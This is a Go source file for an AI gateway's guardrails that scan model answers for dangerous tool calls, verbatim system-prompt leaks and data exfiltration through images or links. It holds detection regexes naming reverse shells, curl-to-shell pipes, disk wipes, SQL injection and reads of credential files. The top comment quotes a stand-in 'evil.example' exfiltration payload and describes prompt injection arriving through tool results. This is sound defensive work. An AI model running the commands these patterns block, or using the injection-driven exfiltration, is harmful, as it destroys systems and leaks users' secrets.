package guard

import (
	"encoding/json"
	"hash/fnv"
	"regexp"
	"sort"
	"strings"
	"time"

	"github.com/selva/ai-gateway/gateway/internal/keystore"
	"github.com/selva/ai-gateway/gateway/internal/reqlog"
)

// Agent and tool abuse (Phase 4, G11). Three guardrails, all on the ANSWER, all rules (no model, no sidecar, microseconds):
//
//	tool_abuse    a tool call the model asks the caller to run that looks like a shell attack, destructive or injected SQL, or a read of files that hold secrets.
//	prompt_leak   the answer repeats a long stretch of the system prompt word for word.
//	exfiltration  the answer carries data out through an image or a link that points at a site nobody in the conversation mentioned
//	              (the classic "![x](https://evil.example/?d=<secret>)" that a chat window loads on its own).
//
// What they cannot do: they read text, they do not understand intent. A tool that legitimately runs `DROP TABLE` (a migration helper) is flagged like an attack, which is
// why the default is to watch and the project decides whether to refuse. A leak that is paraphrased, translated or spelled out letter by letter is not found. An
// exfiltration channel that is not a markdown or HTML image or link (a plain URL the user then clicks, a DNS lookup in a tool call) is not found. A stream is only
// watched: the text has already gone out.

// Guardrail ids (the same ids as the database catalog) and the labels they report.
const (
	ToolAbuse    = "tool_abuse"
	PromptLeak   = "prompt_leak"
	Exfiltration = "exfiltration"

	ToolDenied = "tool_denied" // M4: the tool's NAME is on the deny list, or an allow list exists and does not name it

	ToolShell = "shell"
	ToolSQL   = "sql"
	ToolPath  = "path"
	LeakLabel = "system_prompt"
	ExfilImg  = "image"
	ExfilLink = "link"
)

var agentIDs = [...]string{ToolAbuse, PromptLeak, Exfiltration}

// ProfileSystem is the system prompt alone, used to learn what a prompt-leak check compares the answer with.
var ProfileSystem = Profile{Name: "system", Kinds: kinds(KindSystem)}

// profileOwnText is what the developer and the user wrote, on every turn. The sites named there are "known". Tool results and attached documents are NOT:
// that is where an attacker's page puts the address its hidden instructions want the answer to load.
var profileOwnText = Profile{Name: "own_text", Kinds: kinds(KindSystem, KindUser)}

// AgentModes returns the agent guardrails the policy turns on for the answer: guardrail id -> mode. Nil when none.
func AgentModes(p *keystore.SecurityPolicy) Modes {
	if p == nil {
		return nil
	}
	var m Modes
	for _, id := range agentIDs {
		g, ok := p.Guardrail(id)
		if !ok || !g.AppliesOut() {
			continue
		}
		if m == nil {
			m = Modes{}
		}
		m[id] = g.Mode
	}
	return m
}

// Limits of what is remembered per request for these checks.
const (
	maxAgentSystem = 32 << 10
	maxAgentHosts  = 200
)

// NewAgentContext learns from a request what the answer will be compared with: the system prompt, and the sites the developer and the user mentioned (system prompt and user turns,
// never tool results or documents). Both are kept on the request record until the answer comes back.
func NewAgentContext(api string, body []byte) (system string, hosts []string) {
	var sys strings.Builder
	if segs, err := InputSegments(api, body, ProfileSystem); err == nil {
		for _, s := range segs {
			if sys.Len() > 0 {
				sys.WriteByte('\n')
			}
			sys.WriteString(s.Text)
		}
	}
	system = sys.String()
	if len(system) > maxAgentSystem {
		system = system[:maxAgentSystem]
	}
	seen := map[string]bool{}
	add := func(text string) {
		for _, m := range urlHost.FindAllStringSubmatch(text, -1) {
			h := normHost(m[1])
			if h != "" && !seen[h] && len(seen) < maxAgentHosts {
				seen[h] = true
				hosts = append(hosts, h)
			}
		}
	}
	if segs, err := InputSegments(api, body, profileOwnText); err == nil {
		for _, sg := range segs {
			add(sg.Text)
		}
	}
	sort.Strings(hosts)
	return system, hosts
}

var urlHost = regexp.MustCompile(`(?i)https?://([^/\s:?#"'<>()\[\]\\]+)`)

func normHost(h string) string {
	h = strings.ToLower(strings.TrimSpace(h))
	if i := strings.LastIndexByte(h, '@'); i >= 0 {
		h = h[i+1:]
	}
	return strings.TrimPrefix(strings.TrimSuffix(h, "."), "www.")
}

// AgentContext is what CheckAgent compares an answer with.
type AgentContext struct {
	System string
	Hosts  []string
	// Allow and Deny are the tool names of the tool_abuse guardrail's lists (M4). Set them with WithTools.
	Allow, Deny []string
}

// WithTools returns ac with the tool allow and deny lists of the policy's tool_abuse guardrail.
func (ac AgentContext) WithTools(p *keystore.SecurityPolicy) AgentContext {
	if p != nil {
		if g, ok := p.Guardrail(ToolAbuse); ok {
			ac.Allow, ac.Deny = g.Allow, g.Deny
		}
	}
	return ac
}

// toolName is the name of a call as toolCalls writes it ("name arguments").
func toolName(call string) string {
	if i := strings.IndexAny(call, " \t\n"); i >= 0 {
		return call[:i]
	}
	return call
}

// toolDenied: is this tool name refused by the lists? The deny list wins; an allow list, when there is one, refuses every other name.
func toolDenied(name string, allow, deny []string) bool {
	for _, d := range deny {
		if d == name {
			return true
		}
	}
	if len(allow) == 0 {
		return false
	}
	for _, a := range allow {
		if a == name {
			return false
		}
	}
	return true
}

// CheckAgent runs the agent guardrails of m on an answer in the caller's format and returns the verdicts and, when an exfiltration guardrail in mask mode took data
// out of the text, the rewritten body (nil otherwise). For a stream, body is the raw event stream and nothing is rewritten; the caller caps the actions at flag.
func CheckAgent(api string, stream bool, body []byte, ac AgentContext, m Modes) ([]reqlog.Verdict, []byte) {
	return checkAgent(api, stream, body, ac, m, stream)
}

// CheckAgentHeld is CheckAgent for a stream the gateway is HOLDING BACK (G12): the text has not reached the caller yet, so a block stays a block.
// Nothing is rewritten (a mask guardrail finds but cannot change a held stream).
func CheckAgentHeld(api string, body []byte, ac AgentContext, m Modes) []reqlog.Verdict {
	vs, _ := checkAgent(api, true, body, ac, m, false)
	return vs
}

func checkAgent(api string, stream bool, body []byte, ac AgentContext, m Modes, capToFlag bool) ([]reqlog.Verdict, []byte) {
	if len(m) == 0 {
		return nil, nil
	}
	t0 := time.Now()
	var out []reqlog.Verdict
	add := func(id, label string, n int) {
		out = append(out, reqlog.Verdict{Guardrail: id, Source: SourceRules, Label: label, Action: m[id], Stage: Out, Count: n, Score: 1})
	}
	if mode, on := m[ToolAbuse]; on && mode != "" {
		counts := map[string]int{}
		for _, call := range toolCalls(api, stream, body) {
			if toolDenied(toolName(call), ac.Allow, ac.Deny) {
				counts[ToolDenied]++
			}
			for _, l := range ToolCallFindings(call) {
				counts[l]++
			}
		}
		for _, l := range sortedKeys(counts) {
			add(ToolAbuse, l, counts[l])
		}
	}
	if _, on := m[PromptLeak]; on {
		if n := LeakedWindows(ac.System, AnswerText(api, stream, body)); n >= leakMinWindows {
			add(PromptLeak, LeakLabel, n)
		}
	}
	var newBody []byte
	if mode, on := m[Exfiltration]; on {
		known := knownHosts(ac.Hosts)
		counts := map[string]int{}
		fn := func(s string) string {
			o, imgs, links := exfilText(s, known, mode == Mask && !stream)
			counts[ExfilImg] += imgs
			counts[ExfilLink] += links
			return o
		}
		if stream {
			fn(AnswerText(api, true, body))
		} else if nb, err := WalkAnswer(api, body, fn); err == nil && nb != nil {
			newBody = nb
		}
		for _, l := range sortedKeys(counts) {
			if counts[l] > 0 {
				add(Exfiltration, l, counts[l])
			}
		}
	}
	ms := float64(time.Since(t0).Microseconds()) / 1000
	for i := range out {
		out[i].LatencyMS = ms
	}
	if capToFlag {
		out = Cap(out, Flag)
	}
	return out, newBody
}

func sortedKeys(m map[string]int) []string {
	ks := make([]string, 0, len(m))
	for k := range m {
		ks = append(ks, k)
	}
	sort.Strings(ks)
	return ks
}

// ---------------------------------------------------------------- dangerous tool calls

type toolRule struct {
	label string
	re    *regexp.Regexp
}

func tr(label, pattern string) toolRule { return toolRule{label, regexp.MustCompile(`(?i)` + pattern)} }

var toolRules = []toolRule{
	// shell: wiping, piping a download into a shell, reverse shells, privilege and disk commands
	tr(ToolShell, `\brm\s+(?:-[a-z-]+\s+)*-[a-z]*[rf][a-z]*\s+(?:-[a-z-]+\s+)*(?:/|~|\$home|\*|\.\s|\.$)`),
	tr(ToolShell, `\brm\s+(?:-[a-z-]+\s+)*--no-preserve-root`),
	tr(ToolShell, `\b(?:curl|wget)\b[^|;\n]*\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b`),
	tr(ToolShell, `\bbase64\s+(?:-d|--decode)\b[^|\n]*\|\s*(?:ba|z)?sh\b`),
	tr(ToolShell, `/dev/(?:tcp|udp)/`),
	tr(ToolShell, `\b(?:nc|ncat|netcat)\b[^\n]*\s-[a-z]*e\b`),
	tr(ToolShell, `\bbash\s+-i\b`),
	tr(ToolShell, `\bchmod\s+(?:-r\s+)?[0-7]?777\b`),
	tr(ToolShell, `\bmkfs(?:\.\w+)?\b`),
	tr(ToolShell, `\bdd\s+if=\S+\s+of=/dev/`),
	tr(ToolShell, `>\s*/dev/(?:sd|nvme|hd)\w*`),
	tr(ToolShell, `:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:`),
	tr(ToolShell, `(?:^|[;&|\s])sudo\s+\S`),
	tr(ToolShell, `\bpowershell(?:\.exe)?\b[^\n]*-(?:enc|encodedcommand)\b`),
	// sql: structure destroyed, a statement that changes every row, injection shapes
	tr(ToolSQL, `\bdrop\s+(?:table|database|schema)\b`),
	tr(ToolSQL, `\btruncate\s+(?:table\s+)?[\w."]+`),
	tr(ToolSQL, `\bunion\s+(?:all\s+)?select\b`),
	tr(ToolSQL, `\bxp_cmdshell\b`),
	tr(ToolSQL, `['"]\s*or\s+['"]?1['"]?\s*=\s*['"]?1`),
	tr(ToolSQL, `\bgrant\s+all\b`),
	// files that hold secrets, and walking out of the allowed folder
	tr(ToolPath, `(?:\.\./){2,}`),
	tr(ToolPath, `/etc/(?:passwd|shadow|sudoers)\b`),
	tr(ToolPath, `(?:^|[/\s"'~])\.ssh/|\bid_(?:rsa|ed25519|ecdsa)\b`),
	tr(ToolPath, `\.aws/credentials|\.kube/config|\.netrc\b|\.docker/config\.json`),
	tr(ToolPath, `(?:^|[/\s"'])\.env(?:\.\w+)?(?:$|[\s"'])`),
	tr(ToolPath, `/proc/self/(?:environ|mem|maps)`),
	tr(ToolPath, `c:\\windows\\system32`),
}

var (
	sqlUpdateAll = regexp.MustCompile(`(?is)^\s*update\s+[\w."]+\s+set\b`)
	sqlDeleteAll = regexp.MustCompile(`(?is)^\s*delete\s+from\s+[\w."]+`)
	hasWhere     = regexp.MustCompile(`(?i)\bwhere\b`)
)

// ToolCallFindings returns the kinds of danger in one tool call, written as "name arguments" (what toolCalls returns). Each label at most once.
func ToolCallFindings(call string) []string {
	name, args := call, ""
	if i := strings.IndexAny(call, " \t\n"); i >= 0 {
		name, args = call[:i], strings.TrimSpace(call[i+1:])
	}
	strs := flattenJSONStrings(args)
	text := strings.Join(append([]string{name}, strs...), "\n")
	found := map[string]bool{}
	for _, r := range toolRules {
		if !found[r.label] && r.re.MatchString(text) {
			found[r.label] = true
		}
	}
	for _, str := range strs { // a DELETE or UPDATE with no WHERE changes every row
		if found[ToolSQL] {
			break
		}
		for _, stmt := range strings.Split(str, ";") {
			if (sqlUpdateAll.MatchString(stmt) || sqlDeleteAll.MatchString(stmt)) && !hasWhere.MatchString(stmt) {
				found[ToolSQL] = true
				break
			}
		}
	}
	return sortedBool(found)
}

func sortedBool(m map[string]bool) []string {
	var out []string
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

// flattenJSONStrings returns every string inside a JSON document (so an escaped "\n" or "\"" is a real character the rules can see). Not JSON: the text itself.
func flattenJSONStrings(s string) []string {
	if s == "" {
		return nil
	}
	var v any
	if err := json.Unmarshal([]byte(s), &v); err != nil {
		return []string{s}
	}
	var out []string
	var walk func(any)
	walk = func(x any) {
		switch t := x.(type) {
		case string:
			out = append(out, t)
		case []any:
			for _, e := range t {
				walk(e)
			}
		case map[string]any:
			keys := make([]string, 0, len(t))
			for k := range t {
				keys = append(keys, k)
			}
			sort.Strings(keys)
			for _, k := range keys {
				walk(t[k])
			}
		}
	}
	walk(v)
	return out
}

// ---------------------------------------------------------------- system prompt leaks

const (
	leakWindow     = 8  // words in one comparison window
	leakMinWindows = 5  // matching windows that make a leak: about twelve words copied in a row
	leakMinSystem  = 20 // a system prompt shorter than this has too little to leak
)

func words(s string) []string {
	return strings.FieldsFunc(strings.ToLower(s), func(r rune) bool {
		return !(r >= 'a' && r <= 'z' || r >= '0' && r <= '9' || r > 127)
	})
}

func windowHash(w []string) uint64 {
	h := fnv.New64a()
	for _, x := range w {
		h.Write([]byte(x))
		h.Write([]byte{0})
	}
	return h.Sum64()
}

// LeakedWindows counts the 8-word windows of the answer that also occur, in the same order, in the system prompt. Case, punctuation and spacing do not matter.
// Zero for a system prompt of fewer than 20 words.
func LeakedWindows(system, answer string) int {
	sw := words(system)
	if len(sw) < leakMinSystem || answer == "" {
		return 0
	}
	set := make(map[uint64]struct{}, len(sw))
	for i := 0; i+leakWindow <= len(sw); i++ {
		set[windowHash(sw[i:i+leakWindow])] = struct{}{}
	}
	aw := words(answer)
	n := 0
	for i := 0; i+leakWindow <= len(aw); i++ {
		if _, ok := set[windowHash(aw[i:i+leakWindow])]; ok {
			n++
		}
	}
	return n
}

// ---------------------------------------------------------------- data leaving through images and links

var (
	mdImage  = regexp.MustCompile(`!\[[^\]]*\]\(\s*<?(https?://[^)\s>]+)>?[^)]*\)`)
	htmlImg  = regexp.MustCompile(`(?i)<img\b[^>]*?\bsrc\s*=\s*["']?(https?://[^"'\s>]+)["']?[^>]*>`)
	mdLink   = regexp.MustCompile(`(^|[^!])\[([^\]]*)\]\(\s*<?(https?://[^)\s>]+)>?[^)]*\)`) // not an image: no "!" in front
	linkData = regexp.MustCompile(`\?[^#\s]*=|#.{20,}`)                                      // a query string with a value, or a long fragment: room to carry data
)

// knownHosts turns the hosts of the conversation into a lookup.
func knownHosts(hosts []string) map[string]bool {
	m := make(map[string]bool, len(hosts))
	for _, h := range hosts {
		m[h] = true
	}
	return m
}

func hostKnown(known map[string]bool, rawURL string) bool {
	m := urlHost.FindStringSubmatch(rawURL)
	if m == nil {
		return true
	}
	h := normHost(m[1])
	for h != "" {
		if known[h] {
			return true
		}
		i := strings.IndexByte(h, '.')
		if i < 0 {
			break
		}
		h = h[i+1:] // a site that was mentioned also covers its subdomains
	}
	return false
}

// exfilText finds images that load from a site nobody in the conversation mentioned, and links to such a site that carry a query string or a long fragment.
// With rewrite the images become "[image removed]" and the links keep their text and lose the address. It returns the (maybe rewritten) text and the counts.
func exfilText(s string, known map[string]bool, rewrite bool) (string, int, int) {
	if !strings.Contains(s, "http") {
		return s, 0, 0
	}
	imgs, links := 0, 0
	img := func(sub *regexp.Regexp) {
		s = sub.ReplaceAllStringFunc(s, func(m string) string {
			u := sub.FindStringSubmatch(m)[1]
			if hostKnown(known, u) {
				return m
			}
			imgs++
			if rewrite {
				return "[image removed]"
			}
			return m
		})
	}
	img(mdImage)
	img(htmlImg)
	s = mdLink.ReplaceAllStringFunc(s, func(m string) string {
		sub := mdLink.FindStringSubmatch(m) // prefix, text, address
		if hostKnown(known, sub[3]) || !linkData.MatchString(sub[3]) {
			return m
		}
		links++
		if !rewrite {
			return m
		}
		if strings.TrimSpace(sub[2]) == "" {
			return sub[1] + "[link removed]"
		}
		return sub[1] + sub[2] + " [link removed]"
	})
	return s, imgs, links
}

// agentWords is the sentence part for Summary: what the agent guardrails found, in plain words, never what matched.
func agentWords(vs []reqlog.Verdict, onlyAction string) []string {
	by := map[string][]string{}
	for _, v := range vs {
		if onlyAction != "" && v.Action != onlyAction {
			continue
		}
		switch v.Guardrail {
		case ToolAbuse, Exfiltration:
			by[v.Guardrail] = append(by[v.Guardrail], v.Label)
		case PromptLeak:
			by[PromptLeak] = []string{""}
		}
	}
	var parts []string
	if l := by[ToolAbuse]; len(l) > 0 {
		sort.Strings(l)
		denied := false
		var danger []string
		for _, x := range l {
			if x == ToolDenied {
				denied = true
			} else {
				danger = append(danger, x)
			}
		}
		if len(danger) > 0 {
			parts = append(parts, "a dangerous tool call ("+strings.Join(danger, ", ")+")")
		}
		if denied {
			parts = append(parts, "a tool your policy does not allow")
		}
	}
	if len(by[PromptLeak]) > 0 {
		parts = append(parts, "your system prompt")
	}
	if l := by[Exfiltration]; len(l) > 0 {
		sort.Strings(l)
		parts = append(parts, "data leaving through links ("+strings.Join(l, ", ")+")")
	}
	return parts
}
